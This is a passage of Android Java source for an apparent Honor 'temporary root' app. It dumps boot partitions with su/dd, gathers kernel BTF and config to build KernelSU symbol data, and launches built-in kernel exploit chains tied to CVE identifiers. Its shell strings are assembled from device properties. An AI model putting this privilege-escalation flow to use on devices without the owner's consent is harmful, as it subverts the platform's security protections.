                                            + "注意：boot.img 必须与当前系统/内核匹配；生成的适配资料仅用于临时 root。\n",
                                    "Local boot.img adaptation files:\n\n"
                                            + bootName + ": user-provided boot.img.\n"
                                            + (hasBtf ? "vmlinux.btf: BTF read from the current device.\n" : "")
                                            + (hasCfg ? "kernel-config.gz: current kernel config read from device.\n" : "")
                                            + (gen[0].isEmpty()
                                                    ? "profile/ko-syms not generated: " + gen[2] + "\n"
                                                    : "profile.json / ko-syms.txt: generated temporary-root data.\n")
                                            + "Note: boot.img must match the current system/kernel; the adaptation data is only for temporary root.\n");
                            writeShellFile(base + "/README.txt", readme);
                        } catch (Throwable t) {
                            error = t.toString();
                        }
                        final boolean bootOkFinal = bootOk;
                        final boolean hasBtfFinal = hasBtf;
                        final boolean hasCfgFinal = hasCfg;
                        final String[] genFinal = gen;
                        final String errorFinal = error;
                        final String bootNameFinal = bootName;
                        final String bootHashFinal = bootHash;
                        final String btfHashFinal = btfHash;
                        final String cfgHashFinal = cfgHash;
                        ui.post(new Runnable() {
                            public void run() {
                                if (progress[0] != null) {
                                    try { progress[0].dismiss(); } catch (Throwable ignored) {}
                                }
                                if (bootOkFinal) {
                                    if (!genFinal[0].isEmpty() && !genFinal[1].isEmpty()) {
                                        rememberGeneratedAdapt(currentKernel(), base);
                                        selectedChain = CHAIN_99491;
                                        getSharedPreferences("temp_root", Context.MODE_PRIVATE)
                                                .edit()
                                                .putString("chain", selectedChain)
                                                .apply();
                                        updateQuickModel();
                                        refreshChainRows();
                                    }
                                    setStatus("状态：本地 boot.img 适配资料已生成", "#A8D5BA");
                                    append("[*] " + tr("已保存", "Saved") + ": " + base + "\n");
                                    final Dialog[] holder = new Dialog[1];
                                    LinearLayout content = new LinearLayout(MainActivity.this);
                                    content.setOrientation(LinearLayout.VERTICAL);
                                    int cp = dp(16);
                                    content.setPadding(cp, dp(4), cp, dp(8));
                                    addPathBlock(content, tr("保存目录", "Saved directory"), base);
                                    addFileRow(content, bootNameFinal,
                                            tr("本地 boot.img", "local boot.img"));
                                    if (hasBtfFinal) {
                                        addFileRow(content, "vmlinux.btf",
                                                tr("当前内核 BTF", "current kernel BTF"));
                                    }
                                    if (hasCfgFinal) {
                                        addFileRow(content, "kernel-config.gz",
                                                tr("当前内核配置", "current kernel config"));
                                    }
                                    if (!genFinal[0].isEmpty()) {
                                        addFileRow(content, "profile.json",
                                                tr("生成的临时 root profile",
                                                        "generated temporary-root profile"));
                                        addFileRow(content, "ko-syms.txt",
                                                tr("生成的 KernelSU 符号表",
                                                        "generated KernelSU symbol table"));
                                        addFileRow(content, "vmlinux.elf",
                                                tr("重建的内核 ELF（中间产物）",
                                                        "rebuilt kernel ELF (intermediate)"));
                                    }
                                    addFileRow(content, "adapt-info.json",
                                            tr("设备、来源与 SHA-256", "device, source and SHA-256"));
                                    addFileRow(content, "README.txt",
                                            tr("文件说明", "file description"));
                                    if (!genFinal[0].isEmpty() && !genFinal[1].isEmpty()) {
                                        addCallout(content, tr(
                                                "已从本地 boot.img 生成 profile.json 与 ko-syms.txt；"
                                                        + "点击下方“开始提权”调用 99491 提权流程。",
                                                "profile.json and ko-syms.txt were generated from "
                                                        + "the local boot.img; tap Root now to run the "
                                                        + "99491 chain."), C_MUTED);
                                        Button rootNow = makeButton(
                                                tr("开始提权", "Root now"), C_BTN, C_TEXT);
                                        rootNow.setOnClickListener(new View.OnClickListener() {
                                            public void onClick(View v) {
                                                if (holder[0] != null) {
                                                    try { holder[0].dismiss(); }
                                                    catch (Throwable ignored) {}
                                                }
                                                MainActivity.this.run();
                                            }
                                        });
                                        content.addView(rootNow, dialogButtonParams());
                                    } else {
                                        addCallout(content, tr(
                                                "未生成 profile/ko-syms：" + genFinal[2],
                                                "profile/ko-syms not generated: " + genFinal[2]),
                                                C_WARN);
                                    }
                                    showCardDialog("SELF-ADAPT",
                                            tr("本地适配资料已生成", "Local adapt files created"),
                                            "", content, "", tr("关闭", "Close"),
                                            holder, null, 0.67f);
                                } else {
                                    setStatus("状态：本地 boot.img 适配失败", "#D88F8F");
                                    append("[-] " + tr("本地 boot.img 适配失败", "Local boot adapt failed")
                                            + ": " + errorFinal + "\n");
                                    showMessageCard("SELF-ADAPT",
                                            tr("本地 boot.img 适配失败", "Local boot adapt failed"),
                                            tr("无法读取或复制所选 boot.img。\n\n",
                                                    "Cannot read or copy the selected boot.img.\n\n")
                                                    + errorFinal);
                                }
                            }
                        });
                    }
                }).start();
            }
        }, 150);
    }

    private void startSelfAdapt() {
        append("\n--- " + tr("自助适配", "Self-adapt") + " ---\n");
        setStatus("状态：正在提取当前槽位三个镜像…", "#D8B36C");
        final Dialog[] progress = new Dialog[1];
        LinearLayout progressContent = new LinearLayout(this);
        progressContent.setOrientation(LinearLayout.VERTICAL);
        int cp = dp(16);
        progressContent.setPadding(cp, dp(4), cp, dp(8));
        addCallout(progressContent, tr(
                "正在读取当前槽位 boot、init_boot、vendor_boot，并收集 BTF/内核配置，生成 adapt-info.json 与 SHA-256，请稍候。",
                "Reading the current slot's boot, init_boot, and vendor_boot images, "
                        + "collecting BTF/kernel config, and creating adapt-info.json with "
                        + "SHA-256. Please wait."), C_MUTED);
        progressContent.addView(makeAdaptProgressBar());
        final TextView progressStatus = new TextView(this);
        progressStatus.setText(tr("准备提取…", "Preparing…"));
        progressStatus.setTextColor(C_ACCENT);
        progressStatus.setTextSize(11);
        progressStatus.setLineSpacing(0f, 1.2f);
        progressStatus.setPadding(0, dp(8), 0, 0);
        progressContent.addView(progressStatus);
        showCardDialog("SELF-ADAPT", tr("正在提取", "Extracting"),
                tr("当前槽位三个镜像", "Current slot images"),
                progressContent, "", null, progress, null, 0.60f);
        ui.postDelayed(new Runnable() {
            public void run() {
                new Thread(new Runnable() {
                    public void run() {
                        final String base = "/sdcard/Download/DSH-Go/自助适配/"
                                + Build.MODEL + "/" + currentKernel();
                        String detectedSlot = currentBootSlotSuffix();
                        if (detectedSlot.isEmpty()) {
                            detectedSlot = firstLine(
                                    Shell.exec("getprop ro.boot.slot_suffix")).trim();
                        }
                        if (!"_a".equals(detectedSlot) && !"_b".equals(detectedSlot)) {
                            detectedSlot = "";
                        }
                        final String slot = detectedSlot;
                        Shell.exec("mkdir -p '" + base + "'");
                        updateAdaptProgress(progressStatus,
                                tr("正在读取 boot / init_boot / vendor_boot…",
                                        "Reading boot / init_boot / vendor_boot…"));
                        final String[] kinds = {"boot", "init_boot", "vendor_boot"};
                        final String[] fileNames = new String[kinds.length];
                        final String[] hashes = new String[kinds.length];
                        final List<String> failed = new ArrayList<>();
                        final List<String> errors = new ArrayList<>();
                        for (int i = 0; i < kinds.length; i++) {
                            String kind = kinds[i];
                            String file = kind + slot + ".img";
                            fileNames[i] = file;
                            String partition = "/dev/block/by-name/" + kind + slot;
                            String cmd = "su -c 'dd if=" + partition
                                    + " of=\"" + base + "/" + file + "\" bs=1M' 2>&1 || dd if="
                                    + partition + " of=\"" + base + "/" + file + "\" bs=1M 2>&1";
                            String out = Shell.exec(cmd);
                            boolean ok = Shell.exec(
                                    "test -s '" + base + "/" + file + "' && echo OK")
                                    .contains("OK");
                            if (ok) {
                                String shaLine = firstLine(Shell.exec(
                                        "sha256sum '" + base + "/" + file + "' 2>/dev/null"));
                                hashes[i] = shaLine.length() > 64
                                        ? shaLine.substring(0, 64) : shaLine;
                            } else {
                                failed.add(file);
                                String err = firstLine(out);
                                if (err != null && !err.isEmpty()) {
                                    errors.add(file + ": " + err);
                                }
                            }
                        }
                        updateAdaptProgress(progressStatus,
                                tr("正在收集 vmlinux.btf 与内核配置…",
                                        "Collecting vmlinux.btf and kernel config…"));
                        String btfPath = base + "/vmlinux.btf";
                        String cfgPath = base + "/kernel-config.gz";
                        boolean btfOk = readKernelBtf(btfPath, progressStatus);
                        String btfHash = "";
                        if (btfOk) {
                            String line = firstLine(Shell.exec("sha256sum '" + btfPath
                                    + "' 2>/dev/null"));
                            btfHash = line.length() > 64 ? line.substring(0, 64) : line;
                        }
                        boolean cfgOk = readKernelConfig(cfgPath);
                        String cfgHash = "";
                        if (cfgOk) {
                            String line = firstLine(Shell.exec("sha256sum '" + cfgPath
                                    + "' 2>/dev/null"));
                            cfgHash = line.length() > 64 ? line.substring(0, 64) : line;
                        }
                        final boolean hasBtf = btfOk;
                        final boolean hasCfg = cfgOk;
                        final boolean isGt143204 = isHonor90Gt143204Kernel();
                        String[] genResult = {"", "", ""};
                        if (failed.isEmpty()) {
                            if (isGt143204) {
                                genResult[2] = tr("荣耀 90 GT 使用内置 143204 PGS 链，无需 profile/ko-syms",
                                        "Honor 90 GT uses the built-in 143204 PGS chain; "
                                                + "no profile/ko-syms needed");
                            } else {
                                genResult = generateAdaptFiles(base, fileNames[0],
                                        hasBtf, hasCfg, progressStatus);
                            }
                        }
                        final String[] gen = genResult;
                        if (failed.isEmpty()) {
                            String info = "{\n"
                                    + "  \"model\": \"" + Build.MODEL + "\",\n"
                                    + "  \"device\": \"" + deviceName() + "\",\n"
                                    + "  \"kernel\": \"" + currentKernel() + "\",\n"
                                    + "  \"security_patch\": \"" + Build.VERSION.SECURITY_PATCH + "\",\n"
                                    + "  \"slot\": \"" + slot + "\",\n"
                                    + "  \"target_model\": \"" + targetModelName + "\",\n"
                                    + "  \"target_kernel\": \"" + targetKernelRelease + "\",\n"
                                    + "  \"boot_image\": \"" + fileNames[0] + "\",\n"
                                    + "  \"init_boot_image\": \"" + fileNames[1] + "\",\n"
                                    + "  \"vendor_boot_image\": \"" + fileNames[2] + "\",\n"
                                    + "  \"boot_sha256\": \"" + hashes[0] + "\",\n"
                                    + "  \"init_boot_sha256\": \"" + hashes[1] + "\",\n"
                                    + "  \"vendor_boot_sha256\": \"" + hashes[2] + "\",\n"
                                    + "  \"btf_image\": \"" + (hasBtf ? "vmlinux.btf" : "") + "\",\n"
                                    + "  \"btf_sha256\": \"" + (hasBtf ? btfHash : "") + "\",\n"
                                    + "  \"kernel_config_image\": \"" + (hasCfg ? "kernel-config.gz" : "") + "\",\n"
                                    + "  \"kernel_config_sha256\": \"" + (hasCfg ? cfgHash : "") + "\",\n"
                                    + "  \"generated_profile\": " + (!gen[0].isEmpty()) + ",\n"
                                    + "  \"generated_syms\": " + (!gen[1].isEmpty()) + "\n"
                                    + "}\n";
                            writeShellFile(base + "/adapt-info.json", info);
                            String readme = tr(
                                    "自助适配资料：\n\n"
                                            + fileNames[0] + "：当前槽位 boot 分区镜像。\n"
                                            + fileNames[1] + "：当前槽位 init_boot 分区镜像。\n"
                                            + fileNames[2] + "：当前槽位 vendor_boot 分区镜像。\n"
                                            + (hasBtf ? "vmlinux.btf：当前内核 BTF，供后续生成 profile 使用。\n" : "")
                                            + (hasCfg ? "kernel-config.gz：当前内核配置，供后续生成 profile 使用。\n" : "")
                                            + "adapt-info.json：设备、内核、目标机型与三个镜像的 SHA-256。\n"
                                            + "README.txt：本说明。\n\n"
                                            + (gen[0].isEmpty()
                                                    ? (isGt143204
                                                            ? "荣耀 90 GT（143204 PGS）无需 profile.json / "
                                                                    + "ko-syms.txt；本机镜像与 BTF/config 已保存。\n"
                                                            : "未生成 profile/ko-syms：" + gen[2] + "\n")
                                                    : "profile.json / ko-syms.txt：本次生成的临时 root 适配资料。\n")
                                            + (isGt143204
                                                    ? "注意：荣耀 90 GT 直接使用内置 CVE-2026-143204 PGS 链；"
                                                            + "本机镜像/BTF/config 已保存。\n"
                                                    : "注意：生成后 99491 链会自动使用这些本机适配文件；"
                                                            + "提权仍需满足管理器与运行条件。\n"),
                                    "Self-adapt files:\n\n"
                                            + fileNames[0] + ": current slot boot image.\n"
                                            + fileNames[1] + ": current slot init_boot image.\n"
                                            + fileNames[2] + ": current slot vendor_boot image.\n"
                                            + (hasBtf ? "vmlinux.btf: current kernel BTF for later profile generation.\n" : "")
                                            + (hasCfg ? "kernel-config.gz: current kernel config for later profile generation.\n" : "")
                                            + "adapt-info.json: device, kernel, target model, "
                                            + "and SHA-256 for the three images.\n"
                                            + "README.txt: this note.\n\n"
                                            + (gen[0].isEmpty()
                                                    ? "profile/ko-syms not generated: " + gen[2] + "\n"
                                                    : "profile.json / ko-syms.txt: generated temporary-root "
                                                    + "adaptation files.\n")
                                            + "Note: the 99491 chain will automatically use these generated "
                                            + "files; rooting still depends on the manager and runtime conditions.\n");
                            writeShellFile(base + "/README.txt", readme);
                            ui.post(new Runnable() {
                                public void run() {
                                    if (!gen[0].isEmpty() && !gen[1].isEmpty()) {
                                        rememberGeneratedAdapt(currentKernel(), base);
                                        selectedChain = CHAIN_99491;
                                        getSharedPreferences("temp_root", Context.MODE_PRIVATE)
                                                .edit()
                                                .putString("chain", selectedChain)
                                                .apply();
                                        updateQuickModel();
                                        refreshChainRows();
                                    } else if (failed.isEmpty() && isGt143204) {
                                        rememberGeneratedAdapt(currentKernel(), base);
                                    }
                                    if (progress[0] != null) {
                                        try { progress[0].dismiss(); } catch (Throwable ignored) {}
                                    }
                                    setStatus("状态：适配资料已生成", "#A8D5BA");
                                    append("[*] " + tr("已保存", "Saved") + ": " + base + "\n");
                                    final Dialog[] holder = new Dialog[1];
                                    LinearLayout content = new LinearLayout(MainActivity.this);
                                    content.setOrientation(LinearLayout.VERTICAL);
                                    int cp = dp(16);
                                    content.setPadding(cp, dp(4), cp, dp(8));
                                    addPathBlock(content,
                                            tr("保存目录", "Saved directory"), base);
                                    addFileRow(content, fileNames[0],
                                            tr("当前槽位 boot 镜像", "current slot boot image"));
                                    addFileRow(content, fileNames[1],
                                            tr("当前槽位 init_boot 镜像", "current slot init_boot image"));
                                    addFileRow(content, fileNames[2],
                                            tr("当前槽位 vendor_boot 镜像", "current slot vendor_boot image"));
                                    if (hasBtf) {
                                        addFileRow(content, "vmlinux.btf",
                                                tr("当前内核 BTF", "current kernel BTF"));
                                    }
                                    if (hasCfg) {
                                        addFileRow(content, "kernel-config.gz",
                                                tr("当前内核配置", "current kernel config"));
                                    }
                                    if (!gen[0].isEmpty()) {
                                        addFileRow(content, "profile.json",
                                                tr("生成的临时 root profile",
                                                        "generated temporary-root profile"));
                                        addFileRow(content, "ko-syms.txt",
                                                tr("生成的 KernelSU 符号表",
                                                        "generated KernelSU symbol table"));
                                        addFileRow(content, "vmlinux.elf",
                                                tr("重建的内核 ELF（中间产物）",
                                                        "rebuilt kernel ELF (intermediate)"));
                                    }
                                    addFileRow(content, "adapt-info.json",
                                            tr("设备、内核与 SHA-256", "device, kernel and SHA-256"));
                                    addFileRow(content, "README.txt",
                                            tr("文件说明", "file description"));
                                    if (!gen[0].isEmpty()) {
                                        addCallout(content, tr(
                                                "已生成 profile.json 与 ko-syms.txt；99491 链会自动使用"
                                                        + "这些本机适配文件，仍需确认管理器和漏洞链可用。",
                                                "profile.json and ko-syms.txt were generated; "
                                                        + "the 99491 chain will use these locally generated "
                                                        + "files, but the manager and exploit path still "
                                                        + "need to be available."),
                                                C_MUTED);
                                    } else if (isGt143204) {
                                        addCallout(content, tr(
                                                "荣耀 90 GT 的 5.15.194 使用内置 CVE-2026-143204 PGS 链，"
                                                        + "不需要 profile.json / ko-syms.txt；本机镜像与 "
                                                        + "BTF/config 已保存，可直接开始提权。",
                                                "Honor 90 GT 5.15.194 uses the built-in CVE-2026-143204 PGS "
                                                        + "chain and does not need profile.json / ko-syms.txt. "
                                                        + "The local images and BTF/config are saved; you can "
                                                        + "root now."),
                                                C_MUTED);
                                    } else {
                                        addCallout(content, tr(
                                                "未生成 profile/ko-syms：" + gen[2]
                                                        + "\n\n已下载的适配环境会保留，可稍后重试。",
                                                "profile/ko-syms not generated: " + gen[2]
                                                        + "\n\nThe downloaded adaptation runtime is kept "
                                                        + "for a later retry."),
                                                C_WARN);
                                    }
                                    if ((!gen[0].isEmpty() && !gen[1].isEmpty()) || isGt143204) {
                                        Button rootNow = makeButton(
                                                tr("开始提权", "Root now"), C_BTN, C_TEXT);
                                        rootNow.setOnClickListener(new View.OnClickListener() {
                                            public void onClick(View v) {
                                                if (holder[0] != null) {
                                                    try { holder[0].dismiss(); }
                                                    catch (Throwable ignored) {}
                                                }
                                                MainActivity.this.run();
                                            }
                                        });
                                        content.addView(rootNow, dialogButtonParams());
                                    }
                                    showCardDialog("SELF-ADAPT",
                                            tr("适配资料已生成", "Adapt files created"),
                                            "", content, "", tr("关闭", "Close"),
                                            holder, null, 0.67f);
                                }
                            });
                        } else {
                            final String failedText = String.join(", ", failed);
                            final String errorText = String.join("\n", errors);
                            final boolean allFailed = failed.size() == fileNames.length;
                            final boolean rootActiveNow = isTempRootActive();
                            final boolean channelErrorNow = errorText.contains("ADB 未连接")
                                    || errorText.contains("__ERR__ADB")
                                    || errorText.contains("__ERR__ USB");
                            ui.post(new Runnable() {
                                public void run() {
                                    if (progress[0] != null) {
                                        try { progress[0].dismiss(); } catch (Throwable ignored) {}
                                    }
                                    setStatus("状态：适配提取失败", "#D88F8F");
                                    String detail = failedText;
                                    if (errorText != null && !errorText.isEmpty()) {
                                        detail += "\n" + errorText;
                                    }
                                    append("[-] " + tr("适配提取失败", "adapt extraction failed")
                                            + ": " + detail + "\n");
                                    final Dialog[] holder = new Dialog[1];
                                    LinearLayout content = new LinearLayout(MainActivity.this);
                                    content.setOrientation(LinearLayout.VERTICAL);
                                    int cp = dp(16);
                                    content.setPadding(cp, dp(4), cp, dp(8));
                                    if (rootActiveNow) {
                                        addCallout(content, tr(
                                                "检测到临时 root 仍生效，但本 APP 仍未能读取以下分区：\n"
                                                        + failedText + "\n\n"
                                                        + "请确认已在 SukiSU 超级用户中给本 APP 授权，"
                                                        + "或连接 Shizuku/无线调试后重试。",
                                                "Temporary root is still active, but this app could not read: "
                                                        + failedText + "\n\n"
                                                        + "Make sure this app is allowed in the SukiSU superuser "
                                                        + "list, or connect Shizuku/wireless debugging and retry."),
                                                C_WARN);
                                    } else if (channelErrorNow) {
                                        addCallout(content, tr(
                                                "当前 Shizuku/ADB 运行通道没有连接，命令没有执行"
                                                        + "（不是分区权限问题）：\n" + failedText
                                                        + "\n\n请先在主界面连接 Shizuku 或无线调试，"
                                                        + "或给本 APP 授予 su 权限后重试。",
                                                "The Shizuku/ADB shell channel is not connected, so the "
                                                        + "commands were not executed (not a partition permission "
                                                        + "problem):\n" + failedText
                                                        + "\n\nConnect Shizuku or wireless debugging in the main "
                                                        + "screen, or grant this app su access, then retry."),
                                                C_WARN);
                                    } else {
                                        addCallout(content, tr(
                                                "当前只有 shell 权限，不能读取以下分区：\n"
                                                        + failedText + "\n\n"
                                                        + "未 root 时读不了分区，这是系统限制，不是 Shizuku 授权问题。",
                                                "Shizuku has shell-only privileges and cannot read: "
                                                        + failedText + "\n\n"
                                                        + "Without root the partitions are not readable; "
                                                        + "this is a system restriction, not a Shizuku "
                                                        + "permission problem."),
                                                C_WARN);
                                    }
                                    String curKer = currentKernel();
                                    String honeyLabel = honeyLabelForKernel(curKer);
                                    boolean k98260 = false;
                                    for (String kk : KERNELS_98260) {
                                        if (kk.equals(curKer)) k98260 = true;
                                    }
                                    boolean k143204 = supportsKernel(CHAIN_143204, curKer);
                                    boolean builtin = honeyLabel != null || REL.equals(curKer)
                                            || k98260 || k143204;
                                    if (builtin) {
                                        String chainText = (honeyLabel != null
                                                ? "HOneClick 125 / " + honeyLabel : "")
                                                + (REL.equals(curKer) ? " CVE-2026-99491" : "")
                                                + (k98260 ? " CVE-2026-98260" : "")
                                                + (k143204 ? " CVE-2026-143204" : "");
                                        addCallout(content, tr(
                                                "本内核在内置支持列表中（" + chainText.trim()
                                                        + "）。可以先点下方“继续提权”完成一次临时 root，"
                                                        + "成功后再打开“适配手机”，就能自动提取分区并生成适配资料。",
                                                "This kernel is in the built-in support list ("
                                                        + chainText.trim() + "). Use “Continue rooting” "
                                                        + "to get temporary root first; then open Self-adapt "
                                                        + "again to extract the partitions and generate the files."),
                                                C_ACCENT);
                                    } else {
                                        addCallout(content, tr(
                                                "本内核目前没有内置漏洞链支持；未 root 无法读取分区。"
                                                        + "请从同内核的共享镜像或线刷包获取 boot.img，"
                                                        + "再点下方“选择本地 boot.img”。",
                                                "This kernel is not supported by any built-in chain; "
                                                        + "partitions cannot be read without root. Get a matching "
                                                        + "boot.img (shared image or firmware package) and use "
                                                        + "“Choose local boot.img” below."),
                                                C_MUTED);
                                    }
                                    Button localBootBtn = makeButton(
                                            tr("选择本地 boot.img", "Choose local boot.img"),
                                            C_BTN, C_TEXT);
                                    content.addView(localBootBtn, dialogButtonParams());
                                    localBootBtn.setOnClickListener(new View.OnClickListener() {
                                        public void onClick(View v) {
                                            if (holder[0] != null) {
                                                try { holder[0].dismiss(); } catch (Throwable ignored) {}
                                            }
                                            pickLocalBootImage();
                                        }
                                    });
                                    addPathBlock(content,
                                            tr("手动放置目录", "Manual folder"), base);
                                    if (errorText != null && !errorText.isEmpty()) {
                                        addCallout(content,
                                                tr("错误信息：", "Error: ") + errorText, C_RED);
                                    }
                                    final Runnable footerAction = rootActiveNow
                                            ? new Runnable() {
                                                public void run() {
                                                    startSelfAdapt();
                                                }
                                            }
                                            : new Runnable() {
                                                public void run() {
                                                    MainActivity.this.run();
                                                }
                                            };
                                    showCardDialog("SELF-ADAPT",
                                            allFailed
                                                    ? (rootActiveNow || channelErrorNow
                                                            ? tr("无法读取分区", "Cannot read partitions")
                                                            : tr("需要临时 root", "Temporary root required"))
                                                    : tr("提取不完整", "Partial extraction"),
                                            tr("无法读取全部三个分区", "Cannot read all three partitions"),
                                            content, "", rootActiveNow
                                                    ? tr("重试提取", "Retry extraction")
                                                    : tr("继续提权", "Continue rooting"),
                                            holder, footerAction, 0.62f);
                                }
                            });
                        }
                    }
                }).start();
            }
        }, 150);
    }

    private static void writeShellFile(String path, String content) {
        String b64 = Base64.encodeToString(
                content.getBytes(StandardCharsets.UTF_8), Base64.NO_WRAP);
        Shell.exec("printf '%s' '" + b64 + "' | base64 -d > '" + path + "'");
    }

    private void addModelRow(LinearLayout card, String name, String code,
                             String note, String kernelShort) {
        boolean current = Build.MODEL != null
                && (code.equalsIgnoreCase(Build.MODEL)
                || code.toUpperCase(Locale.ROOT).contains(Build.MODEL.toUpperCase(Locale.ROOT)));
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.VERTICAL);
        row.setBackground(rounded(current ? C_ROW_CURRENT : C_ROW,
                current ? C_ACCENT_DIM : C_STROKE));
        int p = dp(10);
        row.setPadding(p, p, p, p);

        TextView line1 = new TextView(this);
        line1.setText((current ? "● " : "○ ") + name + "（" + code + "）");
        line1.setTextColor(current ? C_ACCENT : C_TEXT);
        line1.setTextSize(13);
        line1.setTypeface(Typeface.DEFAULT_BOLD);
        row.addView(line1);

        TextView line2 = new TextView(this);
        line2.setText(note + " · 内核 " + kernelShort + " · CVE-2026-99491");
        line2.setTextColor(current ? C_ACCENT : C_MUTED);
        line2.setTextSize(11);
        line2.setPadding(0, dp(2), 0, 0);
        row.addView(line2);

        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.bottomMargin = dp(6);
        card.addView(row, lp);
    }

    private void buildUi() {
        ScrollView scroll = new ScrollView(this);
        scroll.setFillViewport(true);
        scroll.setBackground(new GradientDrawable(
                GradientDrawable.Orientation.TOP_BOTTOM,
                new int[]{C_BG_TOP, C_BG}));
        scroll.setVerticalScrollBarEnabled(false);
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        int p = dp(20);
        root.setPadding(p, p, p, p);
        scroll.addView(root);

        LinearLayout topRow = new LinearLayout(this);
        topRow.setOrientation(LinearLayout.HORIZONTAL);
        topRow.setGravity(Gravity.CENTER_VERTICAL);
        ImageButton powerBtn = new ImageButton(this);
        int powerIcon = getResources().getIdentifier("ic_power", "drawable", getPackageName());
        if (powerIcon != 0) powerBtn.setImageResource(powerIcon);
        powerBtn.setColorFilter(C_RED);
        powerBtn.setScaleType(ImageView.ScaleType.CENTER_INSIDE);
        powerBtn.setBackground(iconButtonBackground());
        powerBtn.setPadding(dp(10), dp(10), dp(10), dp(10));
        powerBtn.setContentDescription(tr("电源菜单", "Power menu"));
        powerBtn.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                showPowerMenu();
            }
        });
        topRow.addView(powerBtn, new LinearLayout.LayoutParams(dp(42), dp(42)));
        View topSpacer = new View(this);
        topRow.addView(topSpacer, new LinearLayout.LayoutParams(0, 1, 1f));
        Button settingsBtn = makeIconButton("⚙");
        settingsBtn.setContentDescription(tr("设置", "Settings"));
        settingsBtn.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                showSettingsDialog();
            }
        });
        topRow.addView(settingsBtn, new LinearLayout.LayoutParams(dp(42), dp(42)));
        LinearLayout.LayoutParams topRowLp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        topRowLp.bottomMargin = dp(10);
        root.addView(topRow, topRowLp);

        TextView eyebrow = new TextView(this);
        eyebrow.setText("HONOR  /  TEMPORARY ROOT");
        eyebrow.setTextColor(C_ACCENT);
        eyebrow.setTextSize(10);
        eyebrow.setLetterSpacing(0.14f);
        eyebrow.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        root.addView(eyebrow);

        TextView title = new TextView(this);
        title.setText(tr("荣耀临时 root 工具", "Honor Temp Root"));
        title.setTextColor(C_TEXT);
        title.setTextSize(29);
        title.setTypeface(Typeface.create("sans-serif-light", Typeface.NORMAL));
        title.setPadding(0, dp(4), 0, 0);
        root.addView(title);

        TextView sub = new TextView(this);
        sub.setText(tr("仅本次开机有效 · 重启后需重新执行",
                "Valid for this boot only · rerun after reboot"));
        sub.setTextColor(C_MUTED);
        sub.setTextSize(12);
        sub.setLetterSpacing(0.02f);
        sub.setPadding(0, dp(4), 0, dp(18));
        root.addView(sub);

        successHero = makeSuccessHero();
        successHero.setVisibility(View.GONE);
        LinearLayout.LayoutParams heroLp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        heroLp.bottomMargin = dp(14);
        root.addView(successHero, heroLp);

        // ---- 当前设备状态：默认精简，点“展开”显示其余项 ----
        LinearLayout infoCard = addCard(root);
        infoCard.setPadding(0, 0, 0, 0);
        addInfoRow(infoCard, "ic_info_phone", tr("设备", "Device"),
                deviceName(), C_TEXT, false);
        kernelValue = addInfoRow(infoCard, "ic_info_chip",
                tr("内核", "Kernel"),
                currentKernel(), C_TEXT, true);
        addInfoRow(infoCard, "ic_info_shield", tr("安全补丁", "Security patch"),
                securityPatchValue(), C_TEXT, true);
        uptimeValue = addInfoRow(infoCard, "ic_info_android",
                tr("开机时长", "Uptime"),
                formatUptimeHuman(SystemClock.elapsedRealtime() / 1000),
                C_TEXT, true);
        bootloaderValue = addInfoRow(infoCard, "ic_info_shield",
                tr("Bootloader 状态", "Bootloader status"),
                tr("检测中…", "Checking…"), C_MUTED, true);
        rootStatusValue = addInfoRow(infoCard, "ic_success_check",
                tr("Root 状态", "Root status"),
                tr("检测中…", "Checking…"), C_MUTED, true);
        addInfoRow(infoCard, "ic_info_android", tr("系统版本", "System version"),
                Build.VERSION.RELEASE + " (API " + Build.VERSION.SDK_INT + ")",
                C_TEXT, true);
        addInfoRow(infoCard, "ic_info_slot", tr("启动槽位", "Boot slot"),
                bootSlotValue(), C_TEXT, true);

        infoExtra = new LinearLayout(this);
        infoExtra.setOrientation(LinearLayout.VERTICAL);
        infoExtra.setVisibility(View.GONE);
        infoCard.addView(infoExtra);
        addInfoRow(infoExtra, "ic_info_phone", tr("基带", "Baseband"),
                basebandValue(), C_TEXT, true);
        addInfoRow(infoExtra, "ic_info_fingerprint", tr("指纹", "Fingerprint"),
                Build.FINGERPRINT, C_TEXT, true);
        selinuxValue = addInfoRow(infoExtra, "ic_info_shield",
                tr("SELinux 状态", "SELinux status"),
                tr("检测中…", "Checking…"), C_MUTED, true);
        addInfoDivider(infoCard);
        infoToggle = new TextView(this);
        infoToggle.setText(tr("展开 ▾", "Show all ▾"));
        infoToggle.setTextColor(C_ACCENT);
        infoToggle.setTextSize(11);
        infoToggle.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        infoToggle.setPadding(dp(16), dp(12), dp(16), dp(12));
        infoToggle.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                infoExpanded = !infoExpanded;
                if (infoExtra != null) {
                    infoExtra.setVisibility(infoExpanded ? View.VISIBLE : View.GONE);
                }
                if (infoToggle != null) {
                    infoToggle.setText(infoExpanded
                            ? tr("收起 ▴", "Collapse ▴")
                            : tr("展开 ▾", "Show all ▾"));
                }
            }
        });
        infoCard.addView(infoToggle);

        LinearLayout payloadBox = new LinearLayout(this);
        payloadBox.setOrientation(LinearLayout.VERTICAL);
        int pp = dp(16);
        payloadBox.setPadding(pp, dp(14), pp, pp);
        addSection(payloadBox, tr("当前机型适配的漏洞",
                "Vulnerabilities for this model"));
        String actualKernel = currentKernel();
        boolean mainVuln = supportsKernel(CHAIN_99491, actualKernel);
        boolean vuln98260 = supportsKernel(CHAIN_98260, actualKernel);
        boolean vuln53361 = supportsKernel(CHAIN_53361, actualKernel);
        boolean vuln143204 = supportsKernel(CHAIN_143204, actualKernel);
        boolean vuln43499 = supportsKernel(CHAIN_43499, actualKernel);
        boolean anyVuln = mainVuln || vuln98260 || vuln53361 || vuln143204 || vuln43499;
        if (mainVuln) addVulnLine(payloadBox, "CVE-2026-99491", C_ACCENT);
        if (vuln98260) addVulnLine(payloadBox, "CVE-2026-98260", C_WARN);
